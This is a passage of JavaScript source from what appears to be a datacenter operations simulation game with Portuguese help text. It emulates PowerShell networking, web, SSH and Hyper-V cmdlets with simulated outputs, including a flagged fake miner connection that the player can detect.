  def('Test-NetConnection', 'ComputerName|RemoteAddress|cn:0 Port|RemotePort<int> CommonTCPPort TraceRoute! Hops InformationLevel DiagnoseRouting!', (c) => {
    const q = c.P.ComputerName != null ? fmtValue(c.P.ComputerName) : 'internetbeacon.msedge.net';
    const pr = probe(c.env, q, 1);
    const ip = T.primaryIp(c.state, c.dev) || '169.254.12.7';
    const port = c.P.Port != null ? toNum(c.P.Port) : c.P.CommonTCPPort != null ? { http: 80, rdp: 3389, smb: 445, winrm: 5985 }[lower(c.P.CommonTCPPort)] : null;
    if (!pr) { c.warn('Name resolution of ' + q + ' failed'); c.out(obj('TestNetConnectionResult', { ComputerName: q, RemoteAddress: '', InterfaceAlias: '', SourceAddress: '', PingSucceeded: false })); return; }
    if (port != null) {
      let ok = pr.ok;
      if (ok && !pr.r.ext && pr.r.dev) { const lin = !DCT.sim.hw.isWindows(pr.r.dev); ok = port === 22 || (!lin && [135, 445, 2179, 3389, 5985].includes(port)) || (pr.r.target === 'bmc' && [22, 443, 623].includes(port)); }
      if (ok && pr.r.ext) ok = [80, 443].includes(port);
      if (!ok) { c.warn('TCP connect to (' + pr.r.ip + ' : ' + port + ') failed'); if (!pr.ok) c.warn('Ping to ' + q + ' failed with status: TimedOut'); }
      const o = { ComputerName: q, RemoteAddress: pr.r.ip, RemotePort: port, InterfaceAlias: 'vEthernet (External)', SourceAddress: ip };
      if (!ok) Object.assign(o, { PingSucceeded: pr.ok, PingReplyDetails_RTT: pr.ok ? Math.round(pr.times[0]) + ' ms' : '0 ms' });
      o.TcpTestSucceeded = ok;
      c.out(obj('TestNetConnectionResult', o));
      return;
    }
    if (!pr.ok) c.warn('Ping to ' + q + ' failed with status: TimedOut');
    const o = { ComputerName: q, RemoteAddress: pr.r.ip, InterfaceAlias: 'vEthernet (External)', SourceAddress: ip, PingSucceeded: pr.ok, PingReplyDetails_RTT: pr.ok ? Math.round(pr.times[0]) + ' ms' : '0 ms' };
    if (c.P.TraceRoute) o.TraceRoute = pr.ok ? (pr.r.ext ? [gwOf(ip), '192.0.2.1', '198.18.' + (hash('c1') % 200) + '.1', pr.r.ip] : [pr.r.ip]) : [gwOf(ip), '0.0.0.0', '0.0.0.0'];
    c.out(obj('TestNetConnectionResult', o));
  }, { alias: 'tnc', syn: 'Ping e teste de porta TCP: Test-NetConnection srv-02 -Port 22' });
  VIEWS.TestNetConnectionResult = { list: (o) => Object.keys(o).map((k) => col(k === 'PingReplyDetails_RTT' ? 'PingReplyDetails (RTT)' : k, k, 'l', null, k === 'TraceRoute' ? (v) => toList(v).join('\n') : null)), cls: (o) => (o.TcpTestSucceeded === false || o.PingSucceeded === false ? 'warn' : null) };

  // Conexões TCP
  function tcpConns(env) {
    const { state, dev } = env;
    const ip = T.primaryIp(state, dev) || '0.0.0.0';
    const out = [];
    const L0 = (port, pid) => out.push({ la: '0.0.0.0', lp: port, ra: '0.0.0.0', rp: 0, st: 'Listen', pid });
    L0(22, 3388); L0(135, 1160); L0(445, 4); L0(2179, 3120); L0(5985, 4); L0(47001, 4); L0(49664, 920); L0(49665, 816); L0(49666, 1312); L0(49667, 3120);
    if (V() && V().clusterOf(state, dev.id)) { L0(3343, 4); L0(6600, 3120); }
    out.push({ la: ip, lp: 139, ra: '0.0.0.0', rp: 0, st: 'Listen', pid: 4 });
    out.push({ la: ip, lp: 22, ra: T.NOC.ip, rp: 51234, st: 'Established', pid: W.sessPid(env) - 12 });
    const mn = W.minerAlive(state, dev);
    if (mn) out.push({ la: ip, lp: 49700 + (hash('mp' + dev.id) % 200), ra: W.POOL, rp: 3333, st: 'Established', pid: mn.pid, evil: true });
    if (env.snap && env.snap.net.internetUp) out.push({ la: ip, lp: 49812, ra: '20.190.' + (hash('ms') % 200) + '.' + (hash('ms2') % 250), rp: 443, st: 'TimeWait', pid: 0 });
    return out;
  }
  def('Get-NetTCPConnection', 'LocalAddress:0 LocalPort:1 RemoteAddress RemotePort State OwningProcess AppliedSetting CimSession', (c) => {
    let list = tcpConns(c.env);
    const f = (k, key) => { if (c.P[k] != null) { const vals = toList(c.P[k]).map(fmtValue).map(lower); list = list.filter((x) => vals.some((v) => wildRe(v).test(lower(x[key])))); } };
    f('LocalAddress', 'la'); f('LocalPort', 'lp'); f('RemoteAddress', 'ra'); f('RemotePort', 'rp'); f('State', 'st'); f('OwningProcess', 'pid');
    if (!list.length) return c.err({ msg: 'No matching MSFT_NetTCPConnection objects found by CIM query for instances of the ROOT/StandardCimv2/MSFT_NetTCPConnection class on the  CIM server: SELECT * FROM MSFT_NetTCPConnection  WHERE ' + Object.keys(c.P).filter((k) => !/^(ErrorAction|WarningAction)$/.test(k)).map((k) => '((' + k + ' = ' + fmtValue(c.P[k]) + '))').join(' AND ') + '. Verify query parameters and retry.', cat: 'ObjectNotFound: (MSFT_NetTCPConnection:String) [Get-NetTCPConnection], CimJobException', id: 'CmdletizationQuery_NotFound,Get-NetTCPConnection' });
    for (const x of list.sort((a, b) => (a.st === b.st ? a.lp - b.lp : a.st === 'Listen' ? -1 : 1))) c.out(obj('Microsoft.Management.Infrastructure.CimInstance#ROOT/StandardCimv2/MSFT_NetTCPConnection', { LocalAddress: x.la, LocalPort: x.lp, RemoteAddress: x.ra, RemotePort: x.rp, State: x.st, AppliedSetting: x.st === 'Listen' ? null : x.la.startsWith('10.') ? 'Datacenter' : 'Internet', OwningProcess: x.pid, CreationTime: P.mkDate(x.evil ? W.compromise(c.state, c.dev).openedAt : c.state.time.hour, 0) }, { __evil: x.evil }));
  }, { syn: 'Conexões TCP: Get-NetTCPConnection -State Established' });
  VIEWS['Microsoft.Management.Infrastructure.CimInstance#ROOT/StandardCimv2/MSFT_NetTCPConnection'] = { table: [col('LocalAddress', 'LocalAddress', 'l', 35), col('LocalPort', 'LocalPort', 'r', 9), col('RemoteAddress', 'RemoteAddress', 'l', 35), col('RemotePort', 'RemotePort', 'r', 10), col('State', 'State', 'l', 11), col('AppliedSetting', 'AppliedSetting', 'l', 14), col('OwningProcess', 'OwningProcess', 'r', 13)], cls: (o) => (o.__evil ? 'err' : null) };
  native('netstat', (c) => {
    const a = c.argv.join('').toLowerCase().replace(/[-/]/g, '');
    const all = a.includes('a'), pids = a.includes('o'), bins = a.includes('b');
    if (a.includes('r')) { const R2 = P.NATIVE.route; R2.fn(Object.assign({}, c, { argv: ['print'] })); return; }
    c.outAll(['', 'Active Connections', '', '  Proto  Local Address          Foreign Address        State' + (pids ? '           PID' : '')]);
    const procs = W.procs(c.env);
    for (const x of tcpConns(c.env)) {
      if (!all && x.st === 'Listen') continue;
      const st = { Listen: 'LISTENING', Established: 'ESTABLISHED', TimeWait: 'TIME_WAIT' }[x.st];
      c.out('  ' + pad('TCP', 7) + pad(x.la + ':' + x.lp, 23) + pad(x.ra + ':' + x.rp, 23) + (pids ? pad(st, 16) + x.pid : st));
      if (bins) { const p = procs.find((y) => y.pid === x.pid); c.out(p && p.pid > 4 ? ' [' + (p.path ? p.path.split('\\').pop() : p.name) + ']' : ' Can not obtain ownership information'); }
    }
    if (all) for (const [p, port, pid] of [['UDP', 123, 1388], ['UDP', 500, 1312], ['UDP', 5353, 1472], ['UDP', 5355, 1472]]) c.out('  ' + pad(p, 7) + pad('0.0.0.0:' + port, 23) + pad('*:*', 23) + (pids ? pad('', 16) + pid : ''));
  });
  def('Get-NetFirewallProfile', 'Name:0 Profile PolicyStore', (c) => {
    for (const n of ['Domain', 'Private', 'Public']) c.out(obj('Microsoft.Management.Infrastructure.CimInstance#root/standardcimv2/MSFT_NetFirewallProfile', { Name: n, Enabled: true, DefaultInboundAction: 'NotConfigured', DefaultOutboundAction: 'NotConfigured', AllowInboundRules: 'NotConfigured', LogFileName: '%systemroot%\\system32\\LogFiles\\Firewall\\pfirewall.log', LogMaxSizeKilobytes: 4096, LogAllowed: 'False', LogBlocked: 'False' }));
  }, { syn: 'Perfis do firewall' });
  VIEWS['Microsoft.Management.Infrastructure.CimInstance#root/standardcimv2/MSFT_NetFirewallProfile'] = { list: ['Name', 'Enabled', 'DefaultInboundAction', 'DefaultOutboundAction', 'AllowInboundRules', 'LogFileName', 'LogMaxSizeKilobytes', 'LogAllowed', 'LogBlocked'].map((k) => col(k)) };

  // Web
  function webErr(c, r, url) {
    if (r.err === 'resolve') return c.err({ msg: "The remote name could not be resolved: '" + r.host + "'", cat: 'InvalidOperation: (System.Net.HttpWebRequest:HttpWebRequest) [' + c.spec.name + '], WebException', id: 'WebCmdletWebResponseException,Microsoft.PowerShell.Commands.' + c.spec.name.replace('-', '') + 'Command' });
    if (r.err === 'refused') return c.err({ msg: 'Unable to connect to the remote server', cat: 'InvalidOperation: (System.Net.HttpWebRequest:HttpWebRequest) [' + c.spec.name + '], WebException', id: 'WebCmdletWebResponseException,Microsoft.PowerShell.Commands.' + c.spec.name.replace('-', '') + 'Command' });
    if (r.err === 'timeout') return c.err({ msg: 'The operation has timed out.', cat: 'InvalidOperation: (System.Net.HttpWebRequest:HttpWebRequest) [' + c.spec.name + '], WebException', id: 'WebCmdletWebResponseException,Microsoft.PowerShell.Commands.' + c.spec.name.replace('-', '') + 'Command' });
    void url;
    return c.err({ msg: 'Unable to connect to the remote server', cat: 'InvalidOperation: (System.Net.HttpWebRequest:HttpWebRequest) [' + c.spec.name + '], WebException', id: 'WebCmdletWebResponseException,Microsoft.PowerShell.Commands.' + c.spec.name.replace('-', '') + 'Command' });
  }
  def('Invoke-WebRequest', 'Uri:0 UseBasicParsing! Method OutFile Headers Body ContentType UserAgent TimeoutSec PassThru! UseDefaultCredentials! Proxy MaximumRedirection SessionVariable WebSession', (c) => {
    const url = fmtValue(c.P.Uri);
    const r = http(c.env, url);
    if (!r.ok) return webErr(c, r, url);
    if (c.P.OutFile != null) { c.R.writeFile(fmtValue(c.P.OutFile), r.body, false, c); if (!c.P.PassThru) return; }
    if (!c.P.UseBasicParsing && !c.P.OutFile && /html/.test(r.type)) return c.err({ msg: "The response content cannot be parsed because the Internet Explorer engine is not available, or Internet Explorer's first-launch configuration is not complete. Specify the UseBasicParsing parameter and try again.", cat: 'NotImplemented: (:) [Invoke-WebRequest], NotSupportedException', id: 'WebCmdletIEDomNotSupportedException,Microsoft.PowerShell.Commands.InvokeWebRequestCommand' });
    const content = r.body.join('\n');
    const k = c.env.now();
    const date = P.fmtDate(P.mkDateK(k).__k, 'r');
    c.out(obj('Microsoft.PowerShell.Commands.BasicHtmlWebResponseObject', { StatusCode: 200, StatusDescription: 'OK', Content: content.length > 60 ? content.slice(0, 60).replace(/\n/g, ' ') + '...' : content, RawContent: 'HTTP/1.1 200 OK\nContent-Length: ' + content.length + '\nContent-Type: ' + r.type + '\nDate: ' + date + '\n\n' + content.slice(0, 40) + '...', Forms: null, Headers: '{[Content-Length, ' + content.length + '], [Content-Type, ' + r.type + '], [Date, ' + date + ']}', Images: [], InputFields: [], Links: [], ParsedHtml: null, RawContentLength: content.length }, { __content: content, __alias: { content: 'Content' } }));
  }, { alias: 'iwr curl wget', syn: 'Requisição HTTP (use -UseBasicParsing)' });
  VIEWS['Microsoft.PowerShell.Commands.BasicHtmlWebResponseObject'] = { list: (o) => Object.keys(o).map((k) => col(k)) };
  def('Invoke-RestMethod', 'Uri:0 Method Headers Body ContentType OutFile UseBasicParsing! TimeoutSec UserAgent', (c) => {
    const url = fmtValue(c.P.Uri);
    const r = http(c.env, url);
    if (!r.ok) return webErr(c, r, url);
    c.out(r.body.join('\n'));
  }, { alias: 'irm', syn: 'Requisição HTTP que devolve o conteúdo' });

  // SSH e sessões remotas
  native('ssh', (c) => {
    const a = c.argv;
    let user = null, target = null;
    for (let i = 0; i < a.length; i++) { if (/^-[lpi]$/.test(a[i])) { if (a[i] === '-l') user = a[i + 1]; i++; continue; } if (a[i].startsWith('-')) continue; target = a[i]; break; }
    if (!target) { c.outAll(['usage: ssh [-46AaCfGgKkMNnqsTtVvXxYy] [-B bind_interface] [-b bind_address]', '           [-c cipher_spec] [-D [bind_address:]port] [-E log_file]', '           [-e escape_char] [-F configfile] [-I pkcs11] [-i identity_file]', '           [-J destination] [-L address] [-l login_name] [-m mac_spec]', '           destination [command [argument ...]]']); c.exit = 255; return; }
    if (target.includes('@')) { user = target.split('@')[0]; target = target.split('@')[1]; }
    const r = T.resolve(c.state, target.replace(/\.dc\.local$/i, ''));
    if (!r) { c.out('ssh: Could not resolve hostname ' + target + ': No such host is known. '); c.exit = 255; return; }
    c.R.sshTo = { r, user };
    c.R.halt = true;
  });
  def('Enter-PSSession', 'ComputerName|Cn:0 Credential Port UseSSL! HostName UserName SSHTransport!', (c) => {
    const q = fmtValue(c.P.ComputerName || c.P.HostName);
    const r = T.resolve(c.state, q.replace(/\.dc\.local$/i, ''));
    if (!r || r.target !== 'host' || !r.dev || T.cat(r.dev) !== 'server') return c.err({ msg: 'Connecting to remote server ' + q + ' failed with the following error message : WinRM cannot process the request. The following error occurred while using Kerberos authentication: Cannot find the computer ' + q + '. Verify that the computer exists on the network and that the name provided is spelled correctly. For more information, see the about_Remote_Troubleshooting Help topic.', cat: 'InvalidArgument: (' + q + ':String) [Enter-PSSession], PSRemotingTransportException', id: 'CreateRemoteRunspaceFailed' });
    if (!DCT.sim.hw.isWindows(r.dev)) return c.err({ msg: 'Connecting to remote server ' + q + ' failed with the following error message : WinRM cannot complete the operation. Verify that the specified computer name is valid, that the computer is accessible over the network, and that a firewall exception for the WinRM service is enabled and allows access from this computer. By default, the WinRM firewall exception for public profiles limits access to remote computers within the same local subnet. For more information, see the about_Remote_Troubleshooting Help topic.', cat: 'InvalidArgument: (' + q + ':String) [Enter-PSSession], PSRemotingTransportException', id: 'CreateRemoteRunspaceFailed' });
    c.R.sshTo = { r, user: 'administrator', winrm: true };
    c.R.halt = true;
  }, { alias: 'etsn', syn: 'Sessão PowerShell remota em outro Windows' });

  // =====================================================================
  // Hyper-V
  // =====================================================================
  const VM_STATE = (state, c) => { const st = vms().state(state, c); if (st === 'paused') return vms().pauseReason(state, c) === 'ioerror' ? 'PausedCritical' : 'Paused'; return { running: 'Running', crashed: 'Off', 'shut off': 'Off' }[st] || st; };
  const VM_STATUS = { running: 'Operating normally', crashed: 'The guest operating system reported a crash (bugcheck)', paused: 'Operating normally', 'shut off': 'Operating normally' };
  function vmObj(env, c) {
    const { state, dev } = env;
    const st = vms().state(state, c);
    const running = st === 'running';
    const upS = running ? Math.max(0, (state.time.hour - (c.startedAt || 0)) * 3600 + (env.session.secs || 0)) : 0;
    const name = vms().name(state, c);
    return obj('Microsoft.HyperV.PowerShell.VirtualMachine', {
      Name: name, State: VM_STATE(state, c), CPUUsage: running ? 2 + (hash(c.id + state.time.hour) % 9) : 0, MemoryAssigned: running || st === 'paused' ? c.req.ramGB * GB : 0, Uptime: obj('System.TimeSpan', { TotalSeconds: upS, TotalHours: upS / 3600, TotalDays: upS / 86400, Days: Math.floor(upS / 86400), Hours: Math.floor(upS / 3600) % 24 }, { __str: P.timeSpan(upS, running ? (hash(c.id) % 9000000) + 1000000 : 0) }), Status: st === 'paused' && VM_STATE(state, c) === 'PausedCritical' ? 'Paused-Critical: insufficient disk space' : VM_STATUS[st] || '', Version: '12.0',
      ProcessorCount: c.req.vcpu, MemoryStartup: c.req.ramGB * GB, DynamicMemoryEnabled: false, Generation: 2, Path: 'C:\\ProgramData\\Microsoft\\Windows\\Hyper-V', VMId: W.vmGuid(c).toLowerCase(), VMName: name, ComputerName: host(dev), IntegrationServicesState: running ? 'Up to date' : '', ReplicationState: 'Disabled', Notes: 'Cliente: ' + c.client, AutomaticStartAction: 'StartIfRunning', AutomaticStopAction: 'Save', HardDrives: ['Hard Drive on SCSI controller number 0 at location 0'], NetworkAdapters: ['Network Adapter'], CheckpointType: 'Production', IsClustered: !!(V() && V().clusterOf(state, dev.id)), Heartbeat: running ? 'OkApplicationsUnknown' : null,
    }, { __vm: c, __str: 'VirtualMachine (Name = \'' + name + '\') [Id = \'' + W.vmGuid(c).toLowerCase() + '\']' });
  }
  VIEWS['Microsoft.HyperV.PowerShell.VirtualMachine'] = {
    table: [col('Name', 'Name'), col('State', 'State'), col('CPUUsage(%)', 'CPUUsage', 'l'), col('MemoryAssigned(M)', (o) => Math.round(o.MemoryAssigned / MB), 'l'), col('Uptime', 'Uptime'), col('Status', 'Status'), col('Version', 'Version')],
    cls: (o) => (o.State !== 'Running' ? 'warn' : null),
  };
  const HV = { mod: 'Microsoft.HyperV.PowerShell.Commands' };
  function findVms(c, opts) {
    const { state, dev } = c.env;
    const all = vms().ofHost(state, dev.id);
    const fromPipe = c.input.filter((o) => isObj(o) && o.__vm).map((o) => o.__vm);
    const q = c.P.Name != null ? c.P.Name : c.P.VMName;
    if (c.P.VM != null) return toList(c.P.VM).filter((o) => isObj(o) && o.__vm).map((o) => o.__vm);
    if (q == null) { if (fromPipe.length) return fromPipe; if (opts && opts.need) { c.err({ msg: 'Cannot process command because of one or more missing mandatory parameters: Name.', kind: 'InvalidArgument', exc: 'ParameterBindingException', id: 'MissingMandatoryParameter' }); return []; } return all; }
    const out = [];
    for (const n of toList(q)) {
      const s = fmtValue(n);
      const re = wildRe(s);
      const hit = all.filter((x) => re.test(vms().name(state, x)) || lower(x.client) === lower(s));
      if (!hit.length && !hasWild(s)) c.err({ msg: 'Hyper-V was unable to find a virtual machine with name "' + s + '".', kind: 'InvalidArgument', target: s, exc: 'VirtualizationException', id: 'InvalidParameter' });
      out.push(...hit);
    }
    return out;
  }
  def('Get-VM', 'Name|VMName:0 Id ComputerName ClusterObject', (c) => {
    const list = findVms(c);
    for (const v of list) c.out(vmObj(c.env, v));
    if (list.some((v) => vms().state(c.state, v) === 'crashed')) c.note('(VM com State Off e Status de falha: o convidado travou. Use Start-VM ou Restart-VM -Force)');
    if (list.some((v) => VM_STATE(c.state, v) === 'PausedCritical')) c.note('(PausedCritical: o Hyper-V pausou a VM porque o volume do VHDX encheu — libere espaço em C: e use Resume-VM)');
  }, Object.assign({ syn: 'Máquinas virtuais do host' }, HV));
  /** Aplica uma mudança de estado e traduz falhas para o texto do Hyper-V. */
  function vmChange(c, v, verb, fn) {
    const name = vms().name(c.state, v);
    const r = fn();
    if (r && !r.ok) {
      const space = /ENOSPC|space|espaço|cheio/i.test(r.msg);
      c.err({ msg: "'" + name + "' failed to " + verb + '.\n' + (space ? "Synthetic SCSI Controller (Instance ID " + T.linux.uuid('scsi' + v.id).toUpperCase() + "): Failed to restore with Error 'There is not enough space on the disk.' (0x80070070). (Virtual machine ID " + W.vmGuid(v) + ')' : 'The operation cannot be performed while the object is in its current state.'), cat: 'NotSpecified: (:) [' + c.spec.name + '], VirtualizationException', id: 'OperationFailed' });
      if (!space) c.note('(' + r.msg.split('\n')[0] + ')');
      return false;
    }
    if (c.P.Passthru) c.out(vmObj(c.env, v));
    return true;
  }
  const already = (c) => c.warn('The virtual machine is already in the specified state.');
  def('Start-VM', 'Name|VMName:0 VM ComputerName Passthru! AsJob!', (c) => {
    for (const v of findVms(c, { need: true })) {
      const st = vms().state(c.state, v);
      if (st === 'running') { already(c); continue; }
      vmChange(c, v, st === 'paused' ? 'resume' : 'start', () => (st === 'paused' ? vms().resume(c.state, v) : vms().start(c.state, v)));
    }
  }, Object.assign({ syn: 'Liga uma VM' }, HV));
  def('Stop-VM', 'Name|VMName:0 VM ComputerName Force! TurnOff! Save! Passthru! AsJob!', (c) => {
    for (const v of findVms(c, { need: true })) {
      const st = vms().state(c.state, v);
      if (st === 'shut off' || st === 'crashed') { already(c); continue; }
      if (c.P.Save) { vmChange(c, v, 'save', () => vms().suspend(c.state, v)); continue; }
      vmChange(c, v, c.P.TurnOff ? 'turn off' : 'shut down', () => (c.P.TurnOff ? vms().destroy(c.state, v) : vms().shutdown(c.state, v)));
    }
  }, Object.assign({ syn: 'Desliga uma VM (-TurnOff = arrancar o cabo)' }, HV));
  def('Restart-VM', 'Name|VMName:0 VM ComputerName Force! Type Wait! Passthru! AsJob!', (c) => {
    const list = findVms(c, { need: true });
    if (!list.length) return;
    c.confirm(list, (v) => ({ title: 'Confirm', lines: ['Are you sure you want to perform this action?', 'Restart-VM will restart virtual machine "' + vms().name(c.state, v) + '".'] }), (v) => { vmChange(c, v, 'restart', () => vms().reset(c.state, v)); return []; }, { always: true, force: c.P.Force });
  }, Object.assign({ syn: 'Reinicia uma VM (-Force para não perguntar)' }, HV));
  def('Resume-VM', 'Name|VMName:0 VM ComputerName Passthru! AsJob!', (c) => {
    for (const v of findVms(c, { need: true })) {
      const st = vms().state(c.state, v);
      if (st !== 'paused') { if (st === 'running') already(c); else vmChange(c, v, 'resume', () => ({ ok: false, msg: 'a VM não está pausada' })); continue; }
      vmChange(c, v, 'resume', () => vms().resume(c.state, v));
    }
  }, Object.assign({ syn: 'Retoma uma VM pausada' }, HV));
  def('Suspend-VM', 'Name|VMName:0 VM ComputerName Passthru! AsJob!', (c) => {
    for (const v of findVms(c, { need: true })) { if (vms().state(c.state, v) === 'paused') { already(c); continue; } vmChange(c, v, 'pause', () => vms().suspend(c.state, v)); }
  }, Object.assign({ syn: 'Pausa uma VM' }, HV));
  def('Save-VM', 'Name|VMName:0 VM ComputerName Passthru! AsJob!', (c) => { for (const v of findVms(c, { need: true })) vmChange(c, v, 'save', () => vms().suspend(c.state, v)); }, Object.assign({ syn: 'Salva o estado de uma VM' }, HV));
  def('Remove-VM', 'Name|VMName:0 VM Force! ComputerName', (c) => { c.note('(o NOC não remove VMs de cliente pelo terminal: o contrato é cancelado na tela de clientes)'); }, Object.assign({ syn: 'Apaga uma VM (bloqueado)' }, HV));
  def('Checkpoint-VM', 'Name|VMName:0 SnapshotName:1 VM Passthru!', (c) => { for (const v of findVms(c, { need: true })) c.note('(checkpoint de ' + vms().name(c.state, v) + ' criado e mesclado — sem efeito no jogo)'); }, Object.assign({ syn: 'Checkpoint (snapshot) de uma VM' }, HV));
  def('Get-VMHost', 'ComputerName:0', (c) => {
    const sp = DCT.sim.hw.specs(c.dev);
    c.out(obj('Microsoft.HyperV.PowerShell.VMHost', { Name: host(c.dev), LogicalProcessorCount: sp.vcpu, MemoryCapacity: sp.ramGB * GB, VirtualMachineMigrationEnabled: !!(V() && V().clusterOf(c.state, c.dev.id)), VirtualHardDiskPath: 'C:\\ProgramData\\Microsoft\\Windows\\Virtual Hard Disks', VirtualMachinePath: 'C:\\ProgramData\\Microsoft\\Windows\\Hyper-V', MaximumVirtualMachineMigrations: 2, MaximumStorageMigrations: 2, NumaSpanningEnabled: true, EnableEnhancedSessionMode: false, FullyQualifiedDomainName: T.hostName(c.dev) + '.dc.local' }));
  }, Object.assign({ syn: 'Configuração do Hyper-V no host' }, HV));
  VIEWS['Microsoft.HyperV.PowerShell.VMHost'] = { table: [col('Name', 'Name'), col('LogicalProcessorCount', 'LogicalProcessorCount'), col('MemoryCapacity(M)', (o) => Math.round(o.MemoryCapacity / MB)), col('VirtualMachineMigrationEnabled', 'VirtualMachineMigrationEnabled')] };
  def('Get-VMSwitch', 'Name:0 SwitchType ComputerName', (c) => {
    c.out(obj('Microsoft.HyperV.PowerShell.VMSwitch', { Name: 'External', SwitchType: 'External', NetAdapterInterfaceDescription: 'Teamed-Interface', EmbeddedTeamingEnabled: true, AllowManagementOS: true, BandwidthReservationMode: 'Weight' }));
  }, Object.assign({ syn: 'Switches virtuais' }, HV));
  VIEWS['Microsoft.HyperV.PowerShell.VMSwitch'] = { table: [col('Name', 'Name', 'l', 8), col('SwitchType', 'SwitchType', 'l', 10), col('NetAdapterInterfaceDescription', 'NetAdapterInterfaceDescription')] };
  def('Get-VMNetworkAdapter', 'VMName:0 Name ManagementOS! All! VM', (c) => {
    if (c.P.ManagementOS) { const a = adapters(c.env).find((x) => x.virt); c.out(obj('Microsoft.HyperV.PowerShell.VMNetworkAdapter', { Name: 'External', IsManagementOs: true, VMName: '', SwitchName: 'External', MacAddress: a.mac.replace(/-/g, ''), Status: a.up ? '{Ok}' : '{Degraded}', IPAddresses: [] })); return; }
    const save = c.P.Name; c.P.Name = c.P.VMName; const list = findVms(c); c.P.Name = save;
    for (const v of list) { const run = vms().state(c.state, v) === 'running'; const vip = c.state.ipam.ips.find((i) => i.tenant === v.id); c.out(obj('Microsoft.HyperV.PowerShell.VMNetworkAdapter', { Name: 'Network Adapter', IsManagementOs: false, VMName: vms().name(c.state, v), SwitchName: 'External', MacAddress: '00155D' + T.code('vm' + v.id, 6, '0123456789ABCDEF'), Status: run ? '{Ok}' : '', IPAddresses: run && vip ? [vip.address] : [] })); }
  }, Object.assign({ syn: 'Placas de rede das VMs' }, HV));
  VIEWS['Microsoft.HyperV.PowerShell.VMNetworkAdapter'] = { table: [col('Name', 'Name', 'l', 15), col('IsManagementOs', 'IsManagementOs', 'l', 14), col('VMName', 'VMName', 'l', 20), col('SwitchName', 'SwitchName', 'l', 10), col('MacAddress', 'MacAddress', 'l', 12), col('Status', 'Status', 'l', 10), col('IPAddresses', 'IPAddresses')] };
  const vhdPath = (state, v) => 'C:\\ProgramData\\Microsoft\\Windows\\Virtual Hard Disks\\' + vms().name(state, v) + '.vhdx';
  def('Get-VMHardDiskDrive', 'VMName:0 VM ControllerType ControllerNumber ControllerLocation', (c) => {
    const save = c.P.Name; c.P.Name = c.P.VMName; const list = findVms(c); c.P.Name = save;
    for (const v of list) c.out(obj('Microsoft.HyperV.PowerShell.HardDiskDrive', { VMName: vms().name(c.state, v), ControllerType: 'SCSI', ControllerNumber: 0, ControllerLocation: 0, DiskNumber: null, Path: vhdPath(c.state, v) }));
  }, Object.assign({ syn: 'Discos das VMs' }, HV));
  VIEWS['Microsoft.HyperV.PowerShell.HardDiskDrive'] = { table: [col('VMName', 'VMName', 'l', 20), col('ControllerType', 'ControllerType', 'l', 14), col('ControllerNumber', 'ControllerNumber', 'l', 16), col('ControllerLocation', 'ControllerLocation', 'l', 18), col('DiskNumber', 'DiskNumber', 'l', 10), col('Path', 'Path')] };
  def('Get-VHD', 'Path:0 VMId DiskNumber', (c) => {
    const { state, dev } = c.env;
    const all = vms().ofHost(state, dev.id);
    let list = [];
    if (c.P.Path != null) for (const p of toList(c.P.Path)) { const s = c.fs ? c.fs.abs(c.env.ctx.cwd, fmtValue(p)) : fmtValue(p); const v = all.find((x) => lower(vhdPath(state, x)) === lower(s)); if (v) list.push(v); else c.err({ msg: "Getting the mounted storage instance for the path '" + s + "' failed.\nThe system cannot find the file specified.", kind: 'ObjectNotFound', target: s, exc: 'VirtualizationException', id: 'ObjectNotFound' }); }
    else list = c.input.filter((o) => isObj(o) && o.Path && /\.vhdx$/i.test(o.Path)).map((o) => all.find((x) => lower(vhdPath(state, x)) === lower(o.Path))).filter(Boolean);
    for (const v of list) {
      const u = v.req.storageGB * 0.62;
      c.out(obj('Microsoft.Vhd.PowerShell.VirtualHardDisk', { ComputerName: host(dev), Path: vhdPath(state, v), VhdFormat: 'VHDX', VhdType: 'Dynamic', FileSize: Math.round(u * GB), Size: v.req.storageGB * GB, MinimumSize: Math.round(u * 1.02 * GB), LogicalSectorSize: 512, PhysicalSectorSize: 4096, BlockSize: 33554432, ParentPath: '', DiskIdentifier: T.linux.uuid('vhd' + v.id).toUpperCase(), FragmentationPercentage: hash('fr' + v.id) % 12, Alignment: 1, Attached: vms().state(state, v) !== 'shut off', DiskNumber: null, IsPMEMCompatible: false, AddressAbstractionType: 'None', Number: null }));
    }
  }, Object.assign({ syn: 'Detalhes de um VHDX' }, HV));
  VIEWS['Microsoft.Vhd.PowerShell.VirtualHardDisk'] = { list: (o) => Object.keys(o).map((k) => col(k)) };
  def('Measure-VM', 'Name|VMName:0 VM', (c) => {
    for (const v of findVms(c)) {
      const run = vms().state(c.state, v) === 'running';
      c.out(obj('Microsoft.HyperV.PowerShell.VMMeteringReportForVirtualMachine', { VMName: vms().name(c.state, v), AvgCPU: run ? Math.round(v.req.vcpu * 2100 * 0.5) : 0, AvgRAM: run ? v.req.ramGB * 1024 : 0, MaxRAM: v.req.ramGB * 1024, MinRAM: run ? v.req.ramGB * 1024 : 0, TotalDisk: v.req.storageGB * 1024, NetworkInbound: run ? hash('in' + v.id) % 90000 : 0, NetworkOutbound: run ? hash('out' + v.id) % 400000 : 0 }));
    }
  }, Object.assign({ syn: 'Consumo medido das VMs' }, HV));
  VIEWS['Microsoft.HyperV.PowerShell.VMMeteringReportForVirtualMachine'] = { table: [col('VMName', 'VMName'), col('AvgCPU(MHz)', 'AvgCPU', 'r'), col('AvgRAM(M)', 'AvgRAM', 'r'), col('MaxRAM(M)', 'MaxRAM', 'r'), col('MinRAM(M)', 'MinRAM', 'r'), col('TotalDisk(M)', 'TotalDisk', 'r'), col('NetworkInbound(M)', 'NetworkInbound', 'r'), col('NetworkOutbound(M)', 'NetworkOutbound', 'r')] };
  def('Move-VM', 'Name|VMName:0 DestinationHost:1 VM IncludeStorage! DestinationStoragePath VirtualMachinePath ComputerName AsJob! Passthru!', (c) => {
    const { state, dev } = c.env;
    const list = findVms(c, { need: true });
    if (!list.length) return;
    if (c.P.DestinationHost == null) return c.err({ msg: 'Cannot process command because of one or more missing mandatory parameters: DestinationHost.', kind: 'InvalidArgument', exc: 'ParameterBindingException', id: 'MissingMandatoryParameter' });
    const dq = fmtValue(c.P.DestinationHost);
    const r = T.resolve(state, dq.replace(/\.dc\.local$/i, ''));
    const to = r && r.dev && r.target === 'host' ? r.dev : null;
    const fail = (why, id) => c.err({ msg: 'Virtual machine migration operation for \'' + vms().name(state, list[0]) + '\' failed at migration source \'' + host(dev) + '\'. (Virtual machine ID ' + W.vmGuid(list[0]) + ')\n' + why, cat: 'NotSpecified: (:) [Move-VM], VirtualizationException', id: id || 'OperationFailed' });
